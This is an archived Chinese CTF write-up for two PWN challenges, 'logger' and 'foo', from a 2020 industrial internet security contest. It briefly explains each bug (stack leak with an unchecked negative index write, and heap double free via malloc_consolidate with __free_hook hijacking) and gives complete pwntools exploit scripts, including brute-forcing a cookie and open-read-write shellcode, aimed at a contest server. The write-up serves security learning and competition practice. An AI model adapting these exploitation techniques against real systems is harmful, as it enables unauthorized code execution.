---
title: 2020年全国工业互联网安全技术技能大赛线上初赛-WP
author: nuoye
blog_name: nuoye's blog
blog_url: https://nuoye-blog.github.io/
source_url: https://nuoye-blog.github.io/2020/10/25/a0d88c21
published_at: '2020-10-25'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- ctf
- WP
- PWN
summary: PWNlogger第一次输入Warning时栈上有残留信息，以此leak出libc地址。 Warning_once会对0x67f7b0+idx处地址写入一个值（该值为输入data的长度），并且idx未检查，可以输入负数溢出。
  通过劫持stderr到bss上，布置好函数表，退出时会用到stderr，用system调用sh...
license: 版权归原作者所有
content_hash: sha256:544341cefca20bcce8eb24f74c2dd1c52d1e083f5493aa500dd14317c14f223a
---

> **原文标题**：2020年全国工业互联网安全技术技能大赛线上初赛-WP
> **作者 / 博客**：nuoye（[nuoye's blog](https://nuoye-blog.github.io/)）
> **原文链接**：<https://nuoye-blog.github.io/2020/10/25/a0d88c21>
> **发布日期**：2020-10-25 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## PWN

### logger

第一次输入Warning时栈上有残留信息，以此leak出libc地址。

Warning_once会对0x67f7b0+idx处地址写入一个值（该值为输入data的长度），并且idx未检查，可以输入负数溢出。

通过劫持stderr到bss上，布置好函数表，退出时会用到stderr，用system调用shell即可。

exp：

```python
from pwn import *

#p = process("./logger")

p = remote("39.105.35.195","12432")

libc = ELF("logger").libc

#context.log_level = 'debug'

def Warning1(data):

	p.recvuntil("4. Exit")

	p.sendline("1")

	p.recvuntil("Content:")

	p.send(data)

def Warning_once1(data,idx):

	p.recvuntil("4. Exit")

	p.sendline("2")

	p.recvuntil("Content:")

	p.send(data)

	p.recvuntil("ID:")

	p.send(str(idx))

def error1(data):

	p.recvuntil("4. Exit")

	p.sendline("3")

	p.recvuntil("Content:")

	p.send(data)

one = [0x45226,0x4527a,0xf0364,0xf1207]

Warning1("a"*56)

p.recvuntil("a"*56)

libc_base = u64(p.recv(6)+'\x00\x00')-0x3A2A9

print hex(libc_base)

one_gadget = libc_base +libc.sym['system']

#IO

Warning_once1("1"*(one_gadget&0xff),0)

Warning_once1("1"*((one_gadget>>8)&0xff),1)

Warning_once1("1"*((one_gadget>>16)&0xff),2)

Warning_once1("1"*((one_gadget>>24)&0xff),3)

Warning_once1("1"*((one_gadget>>32)&0xff),4)

Warning_once1("1"*((one_gadget>>40)&0xff),5)

#Warning_once1("1"*((one_gadget>>48)&0xff),6)

Warning_once1("1"*(ord('s')),0x10+0)

Warning_once1("1"*(ord('h')),0x10+1)

Warning_once1("1"*(0xc0),-0x10)

Warning_once1("1"*(0xF7),-0x10+1)

Warning_once1("1"*(0x67),-0x10+2)

Warning_once1("1"*(0x100),-0x10+3)

Warning_once1("1"*(0x100),-0x10+4)

Warning_once1("1"*(0x100),-0x10+5)

Warning_once1("1"*(0xb0-8),0x98)

Warning_once1("1"*(0xF7),0x98+1)

Warning_once1("1"*(0x67),0x98+2)

Warning_once1("1"*(0x100),0x98+3)

Warning_once1("1"*(0x100),0x98+4)

Warning_once1("1"*(0x100),0x98+5)

Warning_once1("1"*(0xb0-0x38),0xe8)

Warning_once1("1"*(0xF8),0xe8+1)

Warning_once1("1"*(0x67),0xe8+2)

Warning_once1("1"*(0x100),0xe8+3)

Warning_once1("1"*(0x100),0xe8+4)

Warning_once1("1"*(0x100),0xe8+5)

Warning_once1("1"*(one_gadget&0xff),0x100+0)

Warning_once1("1"*((one_gadget>>8)&0xff),0x100+1)

Warning_once1("1"*((one_gadget>>16)&0xff),0x100+2)

Warning_once1("1"*((one_gadget>>24)&0xff),0x100+3)

Warning_once1("1"*((one_gadget>>32)&0xff),0x100+4)

Warning_once1("1"*((one_gadget>>40)&0xff),0x100+5)

#gdb.attach(p,'b fprintf\n b system\n b *0x406860')

p.recvuntil("4. Exit")

p.sendline("4")

p.interactive()
```

### foo

用seccomp初始化沙盒，所以堆上会残留信息，以此来leak出libc地址。

接着逐位爆破cookie。

然后利用malloc_consolidate机制，将0x40的堆块合并到topchunk中，再进行guess申请到该地址，并将0x28偏移处改为cookie，即可构成double free。

继续操作将该堆块合并进top chunk中，接着再依次进行申请堆块以及guess即可写fd，通过此操作劫持`__free_hook`。

将`__free_hook`修改为printf即可用格式化字符串来进行leak操作。

操作完毕后0x190的tcache中会存在两个相邻的0x40的堆块，通过guess溢出第二个堆块到第一个堆块的fd，将其修改为页对齐的地址。接着申请到该地址到idx为7处，并修改`__free_hook`为mprotect。接着free(7)，即会将该地址设置为可读写操作。

最后将`__free_hook`为下一申请到的0x190的堆块地址，并用guess在此堆块上写入shellcode进行orw。

exp：

```python
from pwn import *
#p = process("./foo",env = {"LD_PRELOAD":"./libc.so"})
p = remote("39.105.35.195","13452")
libc = ELF("./libc.so")
def add(idx):
	p.recvuntil("Your choice: ")
	p.sendline("1")
	p.recvuntil("Index: ")
	p.sendline(str(idx))
def edit(idx,data):
	p.recvuntil("Your choice: ")
	p.sendline("2")
	p.recvuntil("Index: ")
	p.sendline(str(idx))
	p.recvuntil("Content: ")
	p.send(data)
def show(idx):
	p.recvuntil("Your choice: ")
	p.sendline("3")
	p.recvuntil("Index: ")
	p.sendline(str(idx))
def free(idx):
	p.recvuntil("Your choice: ")
	p.sendline("4")
	p.recvuntil("Index: ")
	p.sendline(str(idx))
def guess(data):
	p.recvuntil("Your choice: ")
	p.sendline("5")
	p.recvuntil("Want the cookie? ")
	p.send(data)
p.sendline("1"*0x800)
add(0)
show(0)
p.recvuntil("Content: ")
libc_base = u64(p.recv(6)+'\x00\x00')-0x3EBCD0
print hex(libc_base)
libc.address =libc_base
#try cookie
cookie = 0
for i in range(0x100):
	add(0)
	edit(0,'\x00'*0x28+p64(i)[0])
	show(0)
	s = p.recvuntil("6. exit")
	if 'Content: ' in s:
		cookie += i
		break
print hex(cookie)
for i in range(1,0x100):
	add(0)
	edit(0,'\x00'*0x28+p64(i*0x100+cookie)[:2])
	show(0)
	s = p.recvuntil("6. exit")
	if 'Content: ' in s:
		cookie += i*0x100
		break
print hex(cookie)
for i in range(1,0x100):
	add(0)
	edit(0,'\x00'*0x28+p64(i*0x10000+cookie)[:3])
	show(0)
	s = p.recvuntil("6. exit")
	if 'Content: ' in s:
		cookie += i*0x10000
		break
print hex(cookie)
for i in range(1,0x100):
	add(0)
	edit(0,'\x00'*0x28+p64(i*0x1000000+cookie)[:4])
	show(0)
	s = p.recvuntil("6. exit")
	if 'Content: ' in s:
		cookie += i*0x1000000
		break
print hex(cookie)
for i in range(8):
	add(i)
for i in range(7):
	free(6-i)
free(7)
for i in range(7):
	p.sendline("1"*0x800)
	guess('\x00'*0x28+p32(cookie))
	free(7)
for i in range(1,9):
	add(i)
show(2)
p.recvuntil("Content: ")
heap = u64(p.recv(6)+'\x00\x00')
print hex(heap)

#overwrite
free(6)
free(7)
free(8)
guess('\x00'*0x28+p32(cookie))
add(0)
add(0)
#leak pie stack
edit(0,p64(libc.sym['__free_hook']))
add(0)
add(0)
edit(0,p64(libc.sym['printf']))#0x3EFD0
edit(1,'%p%14$p')
free(1)
p.recvuntil("0x")
pie = int(p.recv(12),16)-0xFCF
p.recvuntil("0x")
stack = int(p.recv(12),16)

print hex(stack)
print hex(pie)
edit(0,p64(0))
guess('\x00'*0x28+p32(cookie))
guess(p64(0)*7+p64(0x41)+p64((heap&0xffffffffff000)))
add(7)
add(7)
add(7)
edit(0,p64(libc.sym['mprotect']))
free(7)
edit(0,p64(heap+0x180))
#gdb.attach(p,'b free')
shellcode = '''
mov rax,2
mov rdi,'''+str(heap+0x180+0x100)+'''
mov rsi,0
mov rdx,0
syscall

mov rax,0
mov rsi,'''+str(heap+0x180+0x200)+'''
mov rdi,3
mov rdx,0x100
syscall

mov rax,1
mov rsi,'''+str(heap+0x180+0x200)+'''
mov rdi,1
mov rdx,0x100
syscall
'''
shellcode = asm(shellcode,arch='amd64')
guess(shellcode.ljust(0x100,'\x00')+'flag\x00')
p.interactive()
```
